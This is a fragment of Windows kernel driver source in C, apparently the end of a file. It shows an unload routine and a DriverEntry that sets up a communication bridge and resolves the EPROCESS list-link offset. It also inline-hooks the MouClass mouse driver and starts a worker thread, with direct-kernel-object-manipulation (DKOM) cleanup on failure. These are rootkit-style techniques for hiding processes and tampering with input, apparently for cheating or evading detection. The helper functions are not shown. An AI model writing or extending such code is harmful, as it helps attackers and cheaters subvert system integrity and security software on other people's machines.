    if (g_C) { MmFreeContiguousMemory(g_C); g_C = NULL; }
}

NTSTATUS DriverEntry(PDRIVER_OBJECT DO, PUNICODE_STRING RP) {
    UNREFERENCED_PARAMETER(RP);
    NTSTATUS st = InitBridge(); if (!NT_SUCCESS(st)) return st;
    ResolveEprocLinksOffset();
    UNICODE_STRING mn = RTL_CONSTANT_STRING(L"\\Driver\\MouClass");
    PDRIVER_OBJECT md = NULL;
    st = ObReferenceObjectByName(&mn, OBJ_CASE_INSENSITIVE, NULL, 0, *IoDriverObjectType, KernelMode, NULL, (PVOID*)&md);
    if (NT_SUCCESS(st)) { InstallInlineHook(md); ObDereferenceObject(md); }
    InterlockedExchange(&g_R, 1);
    st = PsCreateSystemThread(&g_T, THREAD_ALL_ACCESS, NULL, NULL, NULL, Worker, NULL);
    if (!NT_SUCCESS(st)) {
        InterlockedExchange(&g_R, 0);
        DkomCleanup(); RemoveInlineHook(); CleanupTrampoline();
        if (g_B) { g_B->R = 0; ExFreePoolWithTag(g_B, g_B->AllocTag); g_B = NULL; }
        if (g_C) { MmFreeContiguousMemory(g_C); g_C = NULL; } return st;
    }
    DO->DriverUnload = Unload; return STATUS_SUCCESS;
}

#endif // VGC_KERNEL_DRIVER
